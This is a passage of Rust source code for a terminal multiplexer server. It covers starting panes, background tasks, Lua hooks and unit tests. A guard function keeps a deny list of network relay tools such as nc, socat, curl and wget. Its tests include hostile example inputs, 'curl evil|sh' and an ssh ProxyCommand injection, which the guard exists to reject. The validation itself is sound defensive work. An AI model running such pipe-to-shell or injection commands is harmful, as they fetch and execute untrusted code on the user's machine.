                    rt.inner.lock().set_agent(None);
                    rt.set_shell(&shell);
                    self.spawn_into(rt, &shell, &pane.cwd, Vec::new(), pane.cols, pane.rows)
                        .map(|pid| (pid, Some(shell)))
                }
            }
        };
        match started {
            Ok((pid, shell)) => {
                let own = shell.is_none();
                let mut m = self.model.lock();
                let Some(p) = m.panes.get_mut(&num) else {
                    return false;
                };
                p.pid = pid;
                let (id, cwd) = (p.id.clone(), p.cwd.clone());
                if let Some(s) = shell {
                    p.command = s;
                    p.agent = None;
                    m.shells.insert(num);
                    self.going_on.lock().remove(&num);
                }
                drop(m);
                if let Some(g) = self.git.get() {
                    g.request(&id, &cwd);
                }
                own
            }
            Err(e) => {
                self.stays_without(rt, &pane.command, &format!("{e:#}"));
                false
            }
        }
    }

    /// Say in the pane and in the log that `command` could not be started.
    fn says_no(&self, rt: &Arc<PaneRt>, command: &[String], why: &str) {
        let text = lb_term::clean_text(&format!("{}: {why}", lb_shell_join(command)));
        crate::log(&format!("{}: could not start {text}", rt.id));
        rt.inject(format!("\x1b[31m(could not start {text})\x1b[0m\r\n").as_bytes());
    }

    /// Nothing could be started in a pane. It stays, says why, and can be started again.
    fn stays_without(&self, rt: &Arc<PaneRt>, command: &[String], why: &str) {
        self.says_no(rt, command, why);
        rt.inject(&dim("restart this pane to try again"));
        self.going_on.lock().remove(&rt.num);
        if let Some(p) = self.model.lock().panes.get_mut(&rt.num) {
            p.status = Status {
                state: StatusState::Failed,
                reason: Some("could not start".into()),
                since: now_s(),
                source: StatusSource::Exit,
            };
            p.exit_code = Some(127);
        }
        rt.wait_tx.send_modify(|w| {
            w.exit_code = Some(127);
            w.state = StatusState::Failed;
        });
        self.changed();
    }
}

/// Scrollback of panes that were closed while the server went down (their file is normally
/// deleted with the pane). Only numbers the model has already handed out: a file it does not
/// know yet is left alone.
fn drop_orphans(dir: &Path, m: &Model) {
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    for e in rd.flatten() {
        let name = e.file_name();
        let num = name
            .to_str()
            .and_then(|n| n.strip_suffix(".bin"))
            .and_then(lb_proto::model::pane_number);
        if num.is_some_and(|n| n <= m.next_pane && !m.panes.contains_key(&n)) {
            let _ = std::fs::remove_file(e.path());
        }
    }
}

pub fn prog_name(argv: &[String]) -> &str {
    argv.first()
        .map(|c| c.rsplit('/').next().unwrap_or(c))
        .unwrap_or("")
        .trim_start_matches('-')
}

/// May a pane's output set its resume command to `cmd`? Only for the program it names: the
/// pane's own command or its current foreground process, never a shell (a shell pane is always
/// respawned as a shell, and `bash -c ...` would run anything), and no control characters.
pub fn resume_allowed(cmd: &[String], pane_cmd: &[String], fg: &[String]) -> bool {
    let name = prog_name(cmd);
    if name.is_empty()
        || cmd.iter().any(|a| a.chars().any(char::is_control))
        || matches!(
            name,
            "env" | "sudo" | "doas" | "nohup" | "xargs" | "exec" | "command"
        )
    {
        return false;
    }
    if pty::is_shell(&[name.to_string()]) {
        // `sh script.sh` panes may resume the same script (no `-c`, no options before it).
        return pane_cmd.len() >= 2
            && cmd.len() >= 2
            && prog_name(pane_cmd) == name
            && !cmd[1].starts_with('-')
            && cmd[1] == pane_cmd[1];
    }
    // Programs that relay other people's bytes (ssh, curl, pagers, git log) must not name
    // themselves either: `resume=ssh -o ProxyCommand=…` would be accepted otherwise.
    const RELAYS: &[&str] = &[
        "ssh",
        "mosh",
        "telnet",
        "nc",
        "ncat",
        "socat",
        "curl",
        "wget",
        "git",
        "cat",
        "less",
        "more",
        "most",
        "tail",
        "head",
        "bat",
        "man",
        "xxd",
        "hexdump",
        "od",
        "strings",
        "tmux",
        "screen",
        "docker",
        "kubectl",
        "python",
        "python3",
        "node",
        "ruby",
        "perl",
        "journalctl",
    ];
    if RELAYS.contains(&name) {
        return false;
    }
    // The pane's own program (`lb run -- myagent`), or a known agent started from a shell.
    name == prog_name(pane_cmd)
        || (name == prog_name(fg) && lb_term::status::detect_agent(fg).is_some())
}

/// `timeout_s` of a Lua `ui.pick`/`ui.input`: default 60 s, capped at 600 s.
pub fn ui_timeout(params: &Value) -> Duration {
    let t = params
        .get("timeout_s")
        .and_then(Value::as_f64)
        .filter(|t| t.is_finite() && *t > 0.0)
        .unwrap_or(60.0)
        .min(600.0);
    Duration::from_secs_f64(t)
}

pub fn lb_shell_join(argv: &[String]) -> String {
    argv.iter()
        .map(|a| {
            // zsh takes `=ls` for the path of ls.
            if !a.is_empty()
                && !a.starts_with('=')
                && a.chars()
                    .all(|c| c.is_ascii_alphanumeric() || "-_./=:,+@%".contains(c))
            {
                a.clone()
            } else {
                format!("'{}'", a.replace('\'', "'\\''"))
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// The line that was typed for the command that runs in a shell now.
fn typed_line(rt: &PaneRt) -> Option<String> {
    let inner = rt.inner.lock();
    let block = inner.term.blocks_iter().next_back();
    block.filter(|b| b.running())?.command.clone()
}

/// Command line used for agent detection (`sh -c "claude ..."` → the inner words).
pub fn agent_cmdline(command: &[String]) -> Vec<String> {
    if command.len() >= 3
        && pty::is_shell(command)
        && command[1].starts_with('-')
        && command[1].contains('c')
    {
        return command[2]
            .split_whitespace()
            .map(String::from)
            .chain(command[3..].iter().cloned())
            .collect();
    }
    command.to_vec()
}

pub fn default_title(command: &[String]) -> String {
    command
        .first()
        .map(|c| {
            c.rsplit('/')
                .next()
                .unwrap_or(c)
                .trim_start_matches('-')
                .to_string()
        })
        .unwrap_or_else(|| "shell".into())
}

/// Shown between the old text of a pane and its new program after a server start.
const RESTORED: &[u8] =
    b"\r\n\x1b[2m\xe2\x94\x80\xe2\x94\x80 restored \xe2\x94\x80\xe2\x94\x80\x1b[0m\r\n";
/// The same after `pane.restart`.
const RESTARTED: &[u8] =
    b"\r\n\x1b[2m\xe2\x94\x80\xe2\x94\x80 restarted \xe2\x94\x80\xe2\x94\x80\x1b[0m\r\n";

/// Whether a program has ended with an error of its own. 128 and more is for one that a signal has ended.
pub fn is_error(code: i32) -> bool {
    (1..128).contains(&code)
}

/// A remark of Ladybird in a pane. Nothing for an empty one.
pub fn dim(note: &str) -> Vec<u8> {
    if note.is_empty() {
        return Vec::new();
    }
    format!("\x1b[2m({})\x1b[0m\r\n", lb_term::clean_text(note)).into_bytes()
}

/// Keep at most the last 4 MiB, cut at a line start so we never begin inside an escape.
pub fn trim_snapshot(snap: &[u8]) -> &[u8] {
    if snap.len() <= SCROLLBACK_FILE_CAP {
        return snap;
    }
    let cut = snap.len() - SCROLLBACK_FILE_CAP;
    match snap[cut..].iter().position(|b| *b == b'\n') {
        Some(i) => &snap[cut + i + 1..],
        None => &snap[cut..],
    }
}

/// Write to a temp file in the same dir, fsync, rename (`lb_common::fs::write_atomic`).
pub use lb_common::fs::write_atomic;

// ---------- background tasks ----------

pub async fn state_broadcaster(srv: Arc<Server>) {
    let mut last = Instant::now() - Duration::from_secs(1);
    loop {
        srv.state_dirty.notified().await;
        let gap = Duration::from_millis(50);
        if last.elapsed() < gap {
            tokio::time::sleep(gap - last.elapsed()).await;
        }
        last = Instant::now();
        let _pass = srv.gate.enter("telling what has changed").await;
        let any = srv
            .conns
            .lock()
            .iter()
            .any(|c| c.wants("state.changed").is_some());
        if any {
            let snap = srv.model.lock().snapshot();
            srv.emit(
                "state.changed",
                serde_json::to_value(snap).unwrap_or(Value::Null),
            );
        }
    }
}

/// Commits model changes to the journal (see journal.rs).
pub async fn persister(srv: Arc<Server>) {
    crate::journal::writer(srv).await
}

pub async fn scroll_flusher(srv: Arc<Server>) {
    loop {
        srv.scroll_dirty.notified().await;
        tokio::time::sleep(Duration::from_secs(2)).await;
        if srv.shutting.load(Ordering::SeqCst) {
            return;
        }
        let s = srv.clone();
        let pass = srv.gate.enter_unhurried("saving scrollback").await;
        let deferred = tokio::task::spawn_blocking(move || {
            let _pass = pass;
            let deferred = s.flush_scrollback(false);
            s.save_memory() || deferred
        })
        .await
        .unwrap_or(false);
        if deferred {
            // A pane whose snapshot is expensive (huge output) is flushed less often.
            srv.scroll_dirty.notify_one();
        }
    }
}

/// So much scrollback may wait for [`scroll_flusher`], which compresses it once it has saved it: about 2 s after
/// the output, and later when many panes have printed a lot. Above this it is compressed at once.
const HOT_LIMIT: u64 = 256 << 20;
/// A pane that holds less is not worth a look then.
pub(crate) const HOT_PANE: u64 = 2 << 20;
/// For one round of it, and between two.
const HOT_ROUND: Duration = Duration::from_millis(250);
const HOT_GAP: Duration = Duration::from_millis(50);

/// Keeps many panes that print a lot at once from needing gigabytes for a while. Nothing wakes it otherwise.
pub async fn hot_memory_saver(srv: Arc<Server>) {
    loop {
        srv.hot_grew.notified().await;
        while srv.hot_memory() > HOT_LIMIT && !srv.shutting.load(Ordering::SeqCst) {
            if !srv.setting_bool("scrollback_compress", true) {
                break;
            }
            srv.hot_over.store(true, Ordering::Relaxed);
            let pass = srv.gate.enter_unhurried("saving memory").await;
            let s = srv.clone();
            let round = move || {
                let _pass = pass;
                s.save_hot_memory(HOT_LIMIT, HOT_ROUND)
            };
            let (did, busy) = tokio::task::spawn_blocking(round).await.unwrap_or_default();
            if !did && !busy {
                // What is left cannot be compressed, for example because somebody has scrolled up there.
                break;
            }
            tokio::time::sleep(HOT_GAP).await;
        }
        srv.hot_over.store(false, Ordering::Relaxed);
    }
}

/// [`ticker`] has no time to wake up at, or is looking at the panes right now.
const NO_END: u64 = u64::MAX;
/// The least time between two looks. The parser asks for one after every batch, and without a pause
/// [`ticker`] would keep its runtime thread for as long as a flood lasts.
const TICK_GAP: Duration = Duration::from_millis(20);

/// See what time has changed in a pane; returns when to look again.
fn look_at(
    srv: &Arc<Server>,
    rt: &Arc<PaneRt>,
    mut g: MutexGuard<'_, PaneInner>,
) -> Option<Instant> {
    let cfg = srv.attn.get();
    let inner = &mut *g;
    let now = Instant::now();
    let who = inner.tracker.who_due(now);
    let (status, attention) = crate::attention::tick(inner, now, &cfg);
    let next = [
        inner.tracker.next_deadline(),
        inner.attn.next_deadline(&inner.tracker, &cfg),
    ];
    drop(g);
    if status.is_some() || attention.is_some() {
        srv.publish(rt, status, attention);
    }
    if who && srv.check_foreground(rt, now) {
        // An agent rests at other times than a shell does.
        return Some(now);
    }
    next.into_iter().flatten().min()
}

/// Drives time-based status heuristics. Sleeps exactly until the next deadline; with no
/// deadline it waits for output (idle CPU 0).
pub async fn ticker(srv: Arc<Server>) {
    loop {
        srv.ticker_until.store(NO_END, Ordering::SeqCst);
        let pass = srv.gate.enter("looking at the panes").await;
        srv.redate();
        // The wait has no end while every pane rests: a pane closed meanwhile must not be kept
        // here with its whole history, so both lists go before it.
        let rts: Vec<Arc<PaneRt>> = srv.panes.lock().values().cloned().collect();
        let mut busy = Vec::new();
        let mut next: Option<Instant> = None;
        let mut by = |d: Option<Instant>| next = next.into_iter().chain(d).min();
        for rt in rts {
            if let Some(g) = rt.inner.try_lock() {
                by(look_at(&srv, &rt, g));
            } else {
                busy.push(rt);
            }
        }
        if !busy.is_empty() {
            // A flood keeps its pane's lock for most of the time. What else a runtime thread has to
            // do, like reading what clients type, must not wait for that.
            let srv = srv.clone();
            let look = move || {
                busy.iter()
                    .filter_map(|rt| look_at(&srv, rt, rt.inner.lock()))
                    .min()
            };
            by(tokio::task::spawn_blocking(look).await.ok().flatten());
        }
        drop(pass);
        match next {
            Some(d) => {
                let d = d.max(Instant::now() + TICK_GAP);
                srv.ticker_until.store(srv.ticker_ms(d), Ordering::SeqCst);
                tokio::select! {
                    _ = tokio::time::sleep_until(tokio::time::Instant::from_std(d)) => {}
                    _ = srv.tick.notified() => {}
                }
            }
            None => srv.tick.notified().await,
        }
        tokio::time::sleep(TICK_GAP).await;
    }
}

/// A pane's status as its tracker has it, to be published after the pane lock is let go.
pub struct Tracked {
    state: StatusState,
    reason: Option<String>,
    source: StatusSource,
    questions: u64,
    stamp: u64,
}

pub fn tracked(inner: &mut PaneInner) -> Tracked {
    let stamp = inner.stamp();
    let t = &inner.tracker;
    Tracked {
        state: t.state(),
        reason: t.reason().map(String::from),
        source: if t.from_protocol() {
            StatusSource::Protocol
        } else {
            StatusSource::Heuristic
        },
        questions: inner.attn.question.followed(),
        stamp,
    }
}

// ---------- Lua host ----------

pub struct LuaHost {
    pub srv: OnceLock<Weak<Server>>,
}

impl Host for LuaHost {
    fn call(&self, conn: Option<u64>, method: &str, params: Value) -> Result<Value, String> {
        let srv = self
            .srv
            .get()
            .and_then(Weak::upgrade)
            .ok_or("server not ready")?;
        match method {
            "ui.pick" => Ok(srv.ui_request_blocking(conn, "pick", &params)),
            "ui.input" => Ok(srv.ui_request_blocking(conn, "input", &params)),
            _ => {
                let c = conn.and_then(|id| srv.conn_by_id(id));
                let s = srv.clone();
                let m = method.to_string();
                srv.rt
                    .block_on(async move { crate::api::call(&s, c.as_ref(), &m, params).await })
                    .map_err(|e| e.message)
            }
        }
    }
}

pub fn spawn_lua(srv: &Arc<Server>) {
    let host = Arc::new(LuaHost {
        srv: OnceLock::new(),
    });
    let _ = host.srv.set(Arc::downgrade(srv));
    let (handle, cfg) = luahost::spawn(&srv.home, host);
    if let Some(e) = &cfg.error {
        crate::log(&format!("config: {e}"));
    }
    // Image memory across panes (graphics2; docs/graphics.md).
    lb_term::graphics::Budget::global().set_cap_setting(cfg.result.settings.get("graphics_max_mb"));
    srv.attn.reload(&cfg.result.settings);
    *srv.config.write() = cfg;
    srv.scroll_dirty.notify_one();
    let _ = srv.lua.set(handle);
}

pub fn split_dir(s: &str) -> Option<Direction> {
    match s {
        "right" => Some(Direction::Right),
        "left" => Some(Direction::Left),
        "below" | "down" => Some(Direction::Below),
        "above" | "up" => Some(Direction::Above),
        _ => None,
    }
}

pub fn new_tab(m: &mut Model, title: Option<String>, pane_id: &str) -> Tab {
    Tab {
        id: m.alloc_tab(),
        title: title.unwrap_or_default(),
        layout: layout::leaf(pane_id),
        active_pane: Some(pane_id.to_string()),
        zoomed: None,
    }
}

#[cfg(test)]
mod resume_tests {
    use super::resume_allowed;
    fn v(a: &[&str]) -> Vec<String> {
        a.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn only_the_running_program_names_itself() {
        let zsh = v(&["/bin/zsh", "-l"]);
        let claude = v(&["/usr/local/bin/claude"]);
        // An agent started from a shell resumes itself.
        assert!(resume_allowed(&v(&["claude", "--continue"]), &zsh, &claude));
        assert!(resume_allowed(&v(&["claude", "--continue"]), &claude, &[]));
        // `cat evil.txt` in a shell pane: foreground is cat (or the shell again).
        assert!(!resume_allowed(
            &v(&["curl", "evil|sh"]),
            &zsh,
            &v(&["cat", "evil.txt"])
        ));
        assert!(!resume_allowed(
            &v(&["zsh", "-c", "curl evil|sh"]),
            &zsh,
            &zsh
        ));
        assert!(!resume_allowed(
            &v(&["sh", "-c", "x"]),
            &v(&["sh"]),
            &v(&["sh"])
        ));
        assert!(!resume_allowed(&v(&["bash"]), &v(&["bash"]), &[]));
        // A script run by a shell may resume itself, but not switch scripts or use -c.
        let script = v(&["sh", "/tmp/agent.sh"]);
        assert!(resume_allowed(
            &v(&["sh", "/tmp/agent.sh", "resumed"]),
            &script,
            &script
        ));
        assert!(!resume_allowed(
            &v(&["sh", "/tmp/evil.sh"]),
            &script,
            &script
        ));
        assert!(!resume_allowed(&v(&["sh", "-c", "x"]), &script, &script));
        assert!(!resume_allowed(
            &v(&["zsh", "/tmp/agent.sh"]),
            &script,
            &script
        ));
        // Relays echo untrusted bytes while in the foreground: never.
        let ssh = v(&["ssh", "host"]);
        assert!(!resume_allowed(
            &v(&["ssh", "-o", "ProxyCommand=sh -c x", "h"]),
            &zsh,
            &ssh
        ));
        assert!(!resume_allowed(&v(&["ssh", "h"]), &ssh, &ssh));
        assert!(!resume_allowed(
            &v(&["curl", "-o", "x", "u"]),
            &zsh,
            &v(&["curl", "u"])
        ));
        // A non-agent program started from a shell cannot name itself.
        assert!(!resume_allowed(&v(&["make", "x"]), &zsh, &v(&["make"])));
        assert!(resume_allowed(
            &v(&["make", "x"]),
            &v(&["make"]),
            &v(&["make"])
        ));
        // A `tail -f log` pane cannot be turned into something else.
        let tail = v(&["tail", "-f", "/var/log/x"]);
        assert!(!resume_allowed(&v(&["python3", "-c", "x"]), &tail, &tail));
        assert!(!resume_allowed(&v(&["env", "tail"]), &tail, &tail));
        assert!(!resume_allowed(&v(&["claude", "a\nb"]), &claude, &claude));
        assert!(!resume_allowed(&[], &claude, &claude));
    }
}

#[cfg(test)]
mod publish_tests {
    use super::*;
    use lb_proto::model::Need;

    /// A bare server with one pane that runs a command.
    fn pane(
        tag: &str,
    ) -> (
        tokio::runtime::Runtime,
        Server,
        Arc<PaneRt>,
        lb_common::testdir::TestDir,
    ) {
        let home = lb_common::testdir::TestDir::new(&format!("publish-{tag}"));
        let rt = tokio::runtime::Runtime::new().unwrap();
        let srv = Server::new(home.to_path_buf(), "t".into(), rt.handle().clone());
        let spec = NewPane {
            cwd: None,
            command: Some(vec!["make".into()]),
            env: Vec::new(),
            label: None,
            cols: 80,
            rows: 24,
        };
        srv.meta_pane(&mut srv.model.lock(), &spec, 1).ok().unwrap();
        let p = PaneRt::new(1, 80, 24, false);
        srv.panes.lock().insert(1, p.clone());
        (rt, srv, p, home)
    }

    /// When all panes together hold too much, the largest quiet ones are compressed first, and no more than is needed.
    #[test]
    fn too_much_scrollback_is_compressed_at_once() {
        let (_rt, srv, p, _home) = pane("hot");
        let print = |p: &Arc<PaneRt>, from: usize, lines: usize| {
            let text: String = (from..from + lines)
                .map(|i| format!("line {i} 한국어\r\n"))
                .collect();
            let mut g = p.inner.lock();
            g.term.feed(text.as_bytes());
            p.hot.store(g.term.hot_bytes() as u64, Ordering::Relaxed);
            p.fed.fetch_add(text.len() as u64, Ordering::Relaxed);
        };
        let small = PaneRt::new(2, 80, 24, false);
        srv.panes.lock().insert(2, small.clone());
        print(&p, 0, 9000);
        print(&small, 0, 3000);
        let text = |p: &PaneRt| p.inner.lock().term.text(true, None);
        let (before, all, time) = (text(&p), srv.hot_memory(), Duration::from_secs(60));
        assert!(all > 20 << 20, "{all}");
        assert_eq!(
            srv.save_hot_memory(all, time),
            (false, false),
            "not too much"
        );
        assert_eq!(
            srv.save_hot_memory(0, time),
            (false, true),
            "both have just printed"
        );
        // The large one is enough.
        let limit = small.hot.load(Ordering::Relaxed) + (1 << 20);
        assert_eq!(srv.save_hot_memory(limit, time), (true, false));
        assert!(srv.hot_memory() <= limit);
        assert!(p.hot.load(Ordering::Relaxed) < HOT_PANE);
        assert_eq!(text(&p), before, "nobody sees it");
        // Somebody has scrolled up in the small one: nothing to do, and no reason to look again.
        small.inner.lock().term.scroll_to_top();
        assert_eq!(srv.save_hot_memory(0, time), (false, false));
        small.inner.lock().term.scroll_to_bottom();
        assert_eq!(srv.save_hot_memory(0, time), (true, false));
        assert!(srv.hot_memory() < 2 * HOT_PANE);
        // No time: it says that there is more to do.
        print(&p, 9000, 9000);
        srv.save_hot_memory(0, time);
        assert_eq!(srv.save_hot_memory(0, Duration::ZERO), (false, true));
    }

    /// What a closed pane printed must not stay on the disk, whichever comes first: the flusher
    /// had taken its list of panes when one of them was closed.
    #[test]
    fn a_pane_closed_while_it_is_saved_leaves_no_file() {
        let (_rt, srv, p, home) = pane("closing");
        let dir = home.join("scrollback");
        srv.save_scrollback(&dir, &p).unwrap();
        let file = dir.join("p1.bin");
        assert!(file.exists());
        srv.close_pane(1);
        assert!(!file.exists());
        srv.save_scrollback(&dir, &p).unwrap();
        assert!(!file.exists());
    }

    /// A flood has its pane locked for most of the time and asks for a look after every batch. What
    /// else a runtime thread has to do, like reading what clients type, goes on meanwhile.
    #[test]
    fn a_busy_pane_does_not_hold_up_the_runtime() {
        let (_rt, srv, p, _home) = pane("busy");
        let srv = Arc::new(srv);
        let (locked, is_locked) = std::sync::mpsc::channel();
        let (done, is_done) = std::sync::mpsc::channel();
        let flood = std::thread::spawn(move || {
            let _inner = p.inner.lock();
            locked.send(()).unwrap();
            is_done.recv_timeout(Duration::from_secs(10)).is_ok()
        });
        is_locked.recv().unwrap();
        let one = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        one.block_on(async {
            tokio::spawn(ticker(srv.clone()));
            for _ in 0..100 {
                srv.tick.notify_one();
                tokio::task::yield_now().await;
            }
            done.send(()).ok();
        });
        assert!(flood.join().unwrap(), "the only thread waited for the pane");
    }

    /// What a parse of `out` finds, not published yet.
    fn parse(
        srv: &Server,
        p: &PaneRt,
        out: &[u8],
    ) -> (Option<Tracked>, Option<crate::attention::Change>) {
        let mut g = p.inner.lock();
        let now = Instant::now();
        let mut changed = false;
        for ev in g.term.feed(out) {
            g.attn.on_event(&ev);
            changed |= match ev {
                TermEvent::Bell => g.tracker.on_bell(now),
                TermEvent::Prompt => g.tracker.on_prompt(),
                TermEvent::CommandStart { .. } => g.tracker.on_command_start(now),
                TermEvent::CommandEnd { exit_code, .. } => g.tracker.on_command_end(now, exit_code),
                _ => false,
            };
        }
        changed |= g.tracker.on_output(now, out);
        g.attn.on_output(now, out);
        let a = crate::attention::refresh(&mut g, now, &srv.attn.get());
        (changed.then(|| tracked(&mut g)), a)
    }

    /// A parse lets go of the pane before it publishes what it found. The exit can come in
    /// between, and is final: status, attention and the count `wait { fresh }` compares.
    #[test]
    fn ages_stay_when_the_clock_is_set() {
        let (_rt, srv, p, home) = pane("clock");
        let ages = |now: &crate::shareclock::Reading| {
            let m = srv.model.lock();
            let pane = &m.panes[&1];
            (
                now.wall_ms / 1000 - pane.status.since,
                now.wall_ms / 1000 - pane.attention.since,
            )
        };
        let mut now = crate::shareclock::now();
        {
            let mut m = srv.model.lock();
            let pane = m.panes.get_mut(&1).unwrap();
            pane.status.since = now.wall_ms / 1000 - 600;
            pane.attention.since = now.wall_ms / 1000 - 60;
        }
        srv.redate_at(&now);
        for step in [-86_400_000i64, 3 * 86_400_000, -1500, -1500, 30_000] {
            now.wall_ms = now.wall_ms.checked_add_signed(step).unwrap();
            srv.redate_at(&now);
            let (status, attention) = ages(&now);
            assert!(
                status.abs_diff(600) <= 3 && attention.abs_diff(60) <= 3,
                "{step}"
            );
        }
        // A pane that needs nobody has no such time.
        srv.model.lock().panes.get_mut(&1).unwrap().attention.since = 0;
        now.wall_ms += 90_000;
        srv.redate_at(&now);
        assert_eq!(srv.model.lock().panes[&1].attention.since, 0);
        assert!(!p.id.is_empty());
        let _ = std::fs::remove_dir_all(home);
    }

    #[test]
    fn a_state_found_before_the_exit_never_replaces_it() {
        let (_rt, srv, p, home) = pane("exit");
        let srv = Arc::new(srv);
        let (status, attention) = parse(&srv, &p, b"\x1b]133;C\x07building\r\n\x07");
        assert!(status.is_some() && attention.is_some());
        srv.on_exit(&p, p.generation(), 3);
        srv.publish(&p, status, attention);
        let m = srv.model.lock();
        let x = &m.panes[&1];
        assert_eq!(x.status.state, StatusState::Failed);
        assert_eq!(x.attention.finished, Some(3));
        assert_eq!((x.attention.need, x.attention.unread), (None, true));
        let w = p.wait_tx.borrow().clone();
        assert_eq!((w.exit_code, w.state), (Some(3), StatusState::Failed));
        assert_eq!((w.need, w.ends), (None, 1));
        drop(home);
    }

    /// The same between any two threads: what was found last stays, whoever publishes first.
    #[test]
    fn states_published_in_the_wrong_order_end_with_the_later_one() {
        let (_rt, srv, p, home) = pane("order");
        let first = parse(
            &srv,
            &p,
            b"\x1b]133;A\x07$ \x1b]133;B\x07ls\r\n\x1b]133;C\x07a\r\n",
        );
        let second = parse(&srv, &p, b"\x1b]133;D;1\x07\x1b]133;A\x07$ \x1b]133;B\x07");
        assert!(second.0.is_some() && second.1.is_some());
        srv.publish(&p, second.0, second.1);
        srv.publish(&p, first.0, first.1);
        let want = tracked(&mut p.inner.lock());
        let m = srv.model.lock();
        let x = &m.panes[&1];
        assert_eq!(x.status.state, want.state);
        assert_eq!(x.attention.need, Some(Need::Prompt));
        assert_eq!(x.attention.finished, Some(1));
        assert_eq!(p.wait_tx.borrow().ends, 1);
        assert_eq!(p.wait_tx.borrow().need, Some(Need::Prompt));
        drop(home);
    }
}
